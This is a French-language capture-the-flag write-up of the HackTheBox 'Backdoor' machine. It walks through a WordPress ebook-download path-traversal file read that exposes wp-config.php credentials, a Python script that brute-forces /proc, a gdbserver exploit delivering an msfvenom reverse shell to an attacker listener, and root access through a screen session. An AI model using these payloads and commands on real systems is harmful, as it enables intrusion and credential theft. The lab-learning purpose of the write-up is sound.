---
description: >-
  Backdoor HackTheBox Easy Linux machine writeup covering WordPress local file inclusion Vulnerability (LFI), LFI to RCE (abusing /proc/PID/cmdline), Gdbserver RCE Vulnerability, and abusing Screen (privilege escalation) [Session synchronization], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Backdoor HackTheBox Writeup
{% hint style="warning" %}
**Skills:**

* WordPress Local File Inclusion Vulnerability (LFI)
* LFI to RCE (Abusing /proc/PID/cmdline)
* Gdbserver RCE Vulnerability
* Abusing Screen (Privilege Escalation) \[Session synchronization]
{% endhint %}

## Reconnaissance:

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (933).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (934).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 10.10.11.125 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/{E3B0575C-DF24-40E5-8B6C-8A6FB785B7A3}.png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (22,80,1337)

<figure><img src="../../../.gitbook/assets/image (935).png" alt=""><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80,1337 10.10.11.125 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (936).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/image (937).png" alt=""><figcaption></figcaption></figure>

### Port 80 - WordPress

**Identification de WordPress :**

Avec l'outil **WhatWeb**, le service sur le port 80 est identifié comme étant WordPress.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (938).png" alt=""><figcaption></figcaption></figure></div>

**Énumeration des utilisateurs :**

Un utilisateur valide (admin) est découvert via une attaque de force brute :

<figure><img src="../../../.gitbook/assets/image (939).png" alt=""><figcaption></figcaption></figure>

```bash
wpscan --url http://backdoor.htb/ -e u  
```

<figure><img src="../../../.gitbook/assets/{B3BD7C39-E8C6-4781-A915-B897446509C8}.png" alt=""><figcaption></figcaption></figure>

**Énumération des répertoires avec Gobuster :**

Recherche des répertoires :

```bash
gobuster dir -u http://backdoor.htb/ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

<figure><img src="../../../.gitbook/assets/image (940).png" alt=""><figcaption></figcaption></figure>

## Vulnerability Ebook-Download - LFI

Recherche dans **wp-content/plugins** pour découvrir les plugins actifs :

```
/wp-content/plugins
```

<figure><img src="../../../.gitbook/assets/image (951).png" alt=""><figcaption></figcaption></figure>

Le plugin **ebook-download** présente une vulnérabilité LFI exploitée via :

```
/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=../../../wp-config.php
```

<figure><img src="../../../.gitbook/assets/image (941).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (942).png" alt=""><figcaption></figcaption></figure>

Cette requête permet de télécharger des fichiers arbitraires. En récupérant le fichier `wp-config.php`

<figure><img src="../../../.gitbook/assets/image (943).png" alt=""><figcaption></figcaption></figure>

On obtient les informations suivantes :

* `wordpressuser`
* `MQYBJSaD#DxG6qbm`

<figure><img src="../../../.gitbook/assets/image (944).png" alt=""><figcaption></figcaption></figure>

Ces informations ne permettent pas de se connecter à l’interface `wp-admin`,

<figure><img src="../../../.gitbook/assets/{714DDFEC-5841-4262-9B98-D4B640500219}.png" alt=""><figcaption></figcaption></figure>

## Exploitation LFI

**Énumération des fichiers sensibles :**

Lister les utilisateurs système via /etc/passwd :

```bash
http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=/etc/
```

<figure><img src="../../../.gitbook/assets/image (945).png" alt=""><figcaption></figcaption></figure>

Tentatives de récupération de la clé SSH privée de l'utilisateur `user` :

```bash
curl -s -X GET "http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=/home/user/.ssh/id_rsa"
curl -s -X GET "http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl=/home/user/.ssh/id_rsa.pub"
```

Ces tentatives échouent probablement à cause des permissions restreintes sur ces fichiers.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (946).png" alt=""><figcaption></figcaption></figure></div>

### **LFI - Proc**

**Exploration du proc**

Création d’un script Python pour extraire les informations des processus en explorant `/proc/[PID]/cmdline` :

```python
#!/usr/bin/python3


from pwn import *
import requests, signal, time, pdb

def def_handler(sig, frame):

    print("\n\n[+]] Exiting...\n")
    sys.exit(1)

# Ctrl + c 

signal.signal(signal.SIGINT, def_handler)

# Global Variables 
main_url = "http://backdoor.htb/wp-content/plugins/ebook-download/filedownload.php?ebookdownloadurl="


def makeRequest():
    # /proc/PID/cmdline
    p1 = log.progress("Brute Force Attack")
    p1.status("Starting Brute Force Attack")
    sleep(2)

    for i in range(1, 1000):
        p1.status("Trying with PATH /proc/%s/cmdline" % str(i))
        url = main_url + "/proc/" + str(i) + "/cmdline"
        r = requests.get(url)

        if len(r.content) > 82:
            print("-------------------------------------------------------------------------------------")
            log.info("PATH: /proc/%s/cmdline" % str(i))
            log.info("Total length: %s" %len(r.content))
            print(r.content)
            print("-------------------------------------------------------------------------------------")

if __name__ == '__main__':
    makeRequest()
```

En analysant les processus, le port 1337 est identifié comme un serveur **gdbserver**.

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (947).png" alt=""><figcaption></figcaption></figure></div>

## Port 1337 - gdbserver

Un exploit pour gdbserver est disponible sur **Searchsploit** :

<figure><img src="../../../.gitbook/assets/image (948).png" alt=""><figcaption></figcaption></figure>

**Exploitation de gdbserver :**

```bash
searchsploit -m linux/remote/50539.py
```

1. Générer un shell inversé :

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 PrependFork=true -o rev.bin
```

2. Démarrer un listener sur le port 443 :

```bash
nc -nvlp 443
```

3. Exécuter l’exploit :

```bash
python3 exploit.py 10.10.11.125:1337 rev.bin
```

<figure><img src="../../../.gitbook/assets/image (949).png" alt=""><figcaption></figcaption></figure>

Traiter le shell interactif pour plus de stabilité :

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag User.txt :)

<figure><img src="../../../.gitbook/assets/image (950).png" alt="" width="563"><figcaption></figcaption></figure>

## Privilege Escalation

### SUID - Screen:

#### Identification du binaire SUID

Nous allons chercher les fichiers ayant le bit SUID activé sur le système en utilisant la commande suivante :

```bash
find / -perm -4000 2>/dev/null
```

<figure><img src="../../../.gitbook/assets/image (930).png" alt=""><figcaption></figcaption></figure>

#### Analyse des processus Screen

Pour examiner les processus liés à Screen en cours d'exécution, nous utilisons la commande suivante :

```bash
ps -aux | grep "screen"
```

<div data-full-width="true"><figure><img src="../../../.gitbook/assets/image (931).png" alt=""><figcaption></figcaption></figure></div>

Nous trouvons le processus suivant en cours d'exécution :

{% code overflow="wrap" %}
```bash
/bin/sh -c while true;do sleep 1;find /var/run/screen/S-root/ -empty -exec screen -dmS root \;; done
```
{% endcode %}

Le processus ci-dessus montre que Screen est configuré pour créer une session root si le dossier `/var/run/screen/S-root/` est vide. Grâce à cette configuration, nous pouvons exploiter Screen pour obtenir un accès root.

```bash
screen -x root/
```

### Flag root.txt :)

Après avoir accédé à la session Screen en tant que root, vous avez désormais les privilèges administrateur.

<figure><img src="../../../.gitbook/assets/image (932).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{D1C032C5-4AF8-40F0-97F5-699BA4F70ECE}.png" alt="" width="527"><figcaption></figcaption></figure>
